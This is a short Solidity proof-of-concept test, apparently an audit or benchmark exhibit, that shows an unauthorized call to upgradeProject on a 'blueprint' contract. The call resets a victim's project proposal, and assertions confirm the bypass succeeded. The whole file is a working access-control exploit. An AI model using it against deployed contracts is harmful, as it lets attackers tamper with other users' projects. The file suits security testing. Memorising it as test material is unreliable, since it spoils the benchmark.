// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA77);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("victim-project");
        vm.prank(victim);
        bytes32 req = blueprint.createProjectIDAndProposalRequest(
            pid, "base64RecParam", "https://server.example"
        );

        (, bytes32 propBefore,) = blueprint.getProjectInfo(pid);
        assertEq(propBefore, req, "victim proposal not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 propAfter,) = blueprint.getProjectInfo(pid);
        assertEq(propAfter, bytes32(0), "proposal ID was not reset");
    }
}
